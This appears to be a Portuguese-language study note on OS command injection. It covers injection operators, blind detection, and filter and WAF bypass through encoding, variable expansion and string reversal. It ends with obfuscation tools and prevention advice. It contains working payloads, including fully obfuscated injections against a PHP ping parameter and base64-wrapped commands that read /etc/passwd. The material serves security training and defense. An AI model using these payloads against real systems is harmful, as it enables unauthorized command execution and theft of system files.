# Command Injection

## 1. Definição e tipos

Injection ocorre quando input do usuário é interpretado como parte da sintaxe da query/código, em vez de dado. OWASP Top 10 2021: A03 - Injection.

| Tipo | Quando ocorre | Exemplo de função/vetor |
|---|---|---|
| OS Command Injection | Input usado em comando de SO | PHP: `exec`, `system`, `shell_exec`, `passthru`, `popen`, `proc_open`, backticks. None: `child_process.exec`, `execSync`, `execFile`, `spawn`, `fork` |
|---|---|---|
| Code Injection | Input dentro de função que avalia código | `eval`, `include` dinâmico |
|---|---|---|
| SQL Injection | Input em query SQL | -- |
|---|---|---|
| XSS/HTML Injection | Input exibido no front | -- |
|---|---|---|
| Outros | LDAP, NoSQL, HTTP Header, XPath, IMAP, ORM | -- |


## 2. Detecção

- **Sintoma**: feature que executa comando de SO (ping, criação de arquivo, busca em diretório, leitura de arquivo).
- **Método básico**: anexar operador + comando e observar mudança de output.
- **Blind Injection**: sem output visível, usar:
  - **Time-based**: `sleep 5`, `ping -c 5`
  - **OOB**: DNS/HTTP callback (Burp Collaborator, interactsh)
- **Filtro/WAF**: "input inválido" é sinal, não prova. WAF costuma retornar 403/406; validação de app retorna erro de negócio.


## 3. Operadores de injeção

| Operador | Comportamento |
|---|---|
| `;` | Executa sempre (sequencial) |
|---|---|
| `\n` | Nova linha - executa sequencial |
|---|---|
| `&` | Background |
|---|---|
| `|` | Pipe - output do primeiro vira input do segundo |
|---|---|
| `&&` | Executa o segundo **somente se** o primeiro suceder |
|---|---|
| `||` | Executa o segundo **somente se** o primeiro falhar |
|---|---|
| `` | Sub-shell (backticks)
|---|---|
| `$()` | Sub-shell |


## 4. Bypass de filtros

**Operadores bloqueados**: testar equivalentes URL-encoded (`%3b`, `%26`, `%7c`, `%0a`)


**Espaços bloqueados**:

- Tab: `%09`
- `$IFS`: `${IFS}` ou `$IFS$9` (evita ambiguidade quando concatenado)
- Brace expansion: `{ls,-la}` (bash only)


**Caracteres bloqueados (Linux)**:
 
- `/` via `${PATH:0:1}` (assume `PATH` começando com `/`)
- `;` via `${LS_COLORS:10:1}` (frágil - depende do ambiente)


**Caracteres bloqueados (Windows cmd)**:

- `\` via `%HOMEPATH:~6,-11%` (substring expansion do cmd)


**Comandos bloqueados (blacklist)**:

- Linux/Windows: `w'h'o'a'm'i`, `w"h"o"a"m"i`
- Linux only: `who$@ami`, `w\ho\am\i` (bash remove `\` e expande `$@` vazio; não exige número ímpar)
- Windows cmd only: `who^ami`
- PowerShell: `"whoami"[-1..-20] -join ''` (inverte string)


**Exemplo de leitura de arquivo com bypass**:

```txt
ip=127.0.0.1%0ac'a't%09${PATH:0:1}home${PATH:0:1}1nj3c70r${PATH:0:1}flag.txt
```

## 5. Ofuscação avançada

**Case manipulation**:

- `WhOaMi` (funciona somente em Windows)
- Linux: `$(tr "[A-Z]" "[a-z]"<<<"WhOaMi")`
- Alternativa: `$(a="WhOaMi";printf %s "${a,,}")`


**Comandos invertidos**:

- Linux: `echo 'whoami' | rev` e, em seguida, `$(rev<<<'imaohw')`
- PowerShell: `"whoami"[-1..-20] -join ''` e, em seguida, `iex "$('imaohw'[-1..-20] -join '')"`


**Encoding**:

- Base64 (Linux): `echo -n 'cat /etc/passwd | grep 33' | base64` e, em seguida, `bash<<<$(base64 -d<<<Y2F0IC9ldGMvcGFzc3dkIHwgZ3JlcCAzMw==)`
- Nota: `<<<` é bash-specific; usar `|` se filtrado, ou `bash -c`

- UTF-16LE para base64 (Linux): `printf 'whoami' | iconv -f utf-8 -t utf-16le | base64` (mais portável que `echo -n`)

- PowerShell:
`[Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('whoami'))` e, em seguida, `iex "$([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String('dwBoAG8AYQBtAGkA')))"`

- Alternativas se `bash`/`base64` bloqueados: `sh`, `openssl base64`, `xxd`


**Reconstrução passo a passo de um comando ofuscado**

Considere o seguinte comando:

```bash
find /usr/share | grep root | grep mysql | tail -n 1
```

Vamos começar a construção do equivalente ofuscado.

1. Vamos inverter a string com `rev`

```bash
┌──(kismet㉿sp4rk)-[~]
└─$ echo "find /usr/share/ | grep root | grep mysql | tail -n 1" | rev
1 n- liat | lqsym perg | toor perg | /erahs/rsu/ dnif
```


2. Vamos substituir caracteres problemáticos por expansões

Aqui está o ponto central: em vez de usar `/`, `|`, espaço e `-` diretamente (que podem estar filtrados), usamos **expansões de variável** que produzem esses caracteres em tempo de execução.


| Caractere | Substituição | O que produz |
|---|---|---|
| `/` | `${PATH:0:1}` | Primeiro caractere de `PATH` = `/` |
|---|---|---|
| `|` | `${PATH:0:1}` não serve; usa-se `%0a` (newline) ou `$IFS` | Newline separa comandos como `;`
|---|---|---|
| espaço | `${IFS}` ou `${IFS$9}` | Espaço/tab |
|---|---|---|
| `-` | `${PATH:0:1}` não serve; usa-se `%0a` ou literal | -- |

Mas vamos usar uma abordagem diferente: vamos **codificar os separadores como `%0a` (newline URL-encoded) e usar `rev` para inverter a string inteira**, e depois executar com `$(...)`


3. Versão reconstruída

Uma versão limpa e executável do nosso exemplo de agora:

```bash
$(rev<<<'1 n- liat | lqsym perg | toor perg | /erahs/rsu/ dnif')
```

Como usa `|`, espaço e `/` literais, vamos dar bypass no filtro e terminando com uma versão ofuscada.

Vamos imaginar que a aplicação tenha um parâmetro `ip` que chega ao servidor e é usado da seguinte forma:

```php
system("ping -c 1 " . $_GET['ip']);
```

Então, usamos o seguinte payload URL-encoded para passar pelo filtro do frontend:

```text
127.0.0.1%0a$(rev<<<'1 -n liat | lqsym perg | toor perg | erahs/rsu/ dnif')
```

**O que acontece no servidor**:

a. O servidor web decodifica `%0a` -> newline real
b. O comando final executado é:

```bash
ping -c 1 127.0.0.1
$(rev<<<'1 -n liat | lqsym perg | toor perg | erahs/rsu/ dnif')
```

c. O `$(...)` executa `rev` sobre a string invertida, produzindo:

```text
find /usr/share/ | grep root | grep mysql | tail -n 1
```

d. O shell executa esse comando

**Mas isso ainda usa `/`, `|` e espaços literais** - se esses estiverem filtrados, falha. Então a versão totalmente ofuscada seria:

```bash
127.0.0.1%0a$(rev<<<'1${IFS}-n${IFS}liat${IFS}${PATH:0:1}${IFS}lqsym${IFS}perg${IFS}${PATH:0:1}${IFS}toor${IFS}perg${IFS}${PATH:0:1}${IFS}erahs${PATH:0:1}rsu${PATH:0:1}${IFS}dnif')
```

**Explicação de cada peça**:

| Peça | Função |
|---|---|
| `127.0.0.1` | Input legítimo para o `ping` |
|---|---|
| `%0a` | Newline URL-encoded - separa `ping` do próximo comando |
|---|---|
| `$(...)` | Sub-shell - executa o que está dentro e substitui pelo output |
|---|---|
| `rev<<<'...'` | `rev` inverte a string do here-string |
|---|---|
| `' -n liat | lqsym perg | ...'` | String invertida do comando original |
|---|---|
| `${IFS}` | Expande para espaço/tab - evita espaço literal |
|---|---|
| `${PATH:0:1}` | Expande para `/` - evita barra lateral |


**Resultando no comando no início desse tópico**


### Por que funciona

1. **Camada 1 - URL encoding**: `%0a` passa pelo filtro do frontend como texto inocente; o servidor web decodifica para newline antes de passar ao shell.

2. **Camada 2 - Sub-shell**: `$(...)` faz o shell executar o comando interno e substituir pelo output.

3. **Camada 3 - Inversão**: `rev<<<'...'` inverte a string, então o comando final não aparece literalmente no payload (evita blacklist de strings como `find`, `grep`, `mysql`).

4. **Camada 4 - Expansão de variável**: `${IFS}` e `${PATH:0:1}` produzem espaço e `/` em tempo de execução, evitando filtros de caracteres.



## 6. Ferramentas

- **Bashfuscator** (Linux):

`git clone https://github.com/Bashfuscator/Bashfuscator`

`pip3 install 'setuptools==65'`

`python3 setup.py install --user`

`./bashfuscator -c 'cat /etc/passwd' -s 1 -t 1 --no-mangling --layers 1`


- **Invoke-DOSfuscation** (Windows/PowerShell):

`git clone https://github.com/danielbohannon/Invoke-DOSfuscation.git`

`Import-Module .\Invoke-DOSFuscation.psd1`

`Invoke-DOSfuscation`


## 7. Prevenção

1. **Evitar funções de sistema** - user built-ins seguros (ex: `fsockopen` em PHP em vez de `ping`).

2. **Validação de input** - allowlist (ex: `filter_var($_GET['ip']), FILTER_VALIDATE_IP)`). Denylist é frágil.

3. **Configuração do servidor**:

- WAF built-in (`mod_security`) + WAF externo (Cloudflare, Fortinet, Imperva)
- Least Privilege (webserver como `www-data`)
- `disable_functions=system,...` (nota: pode ser bypassado em versões antigas)
- `open_basedir='/var/www/html'` (protege leitura de arquivos, não command injection em si)
- Normalizar e validar URLs (cuidado: rejeitar non-ASCII pode quebrar i18n)
- Evitar libs/módulos sensíveis/desatualizados (ex: PHP CGI)

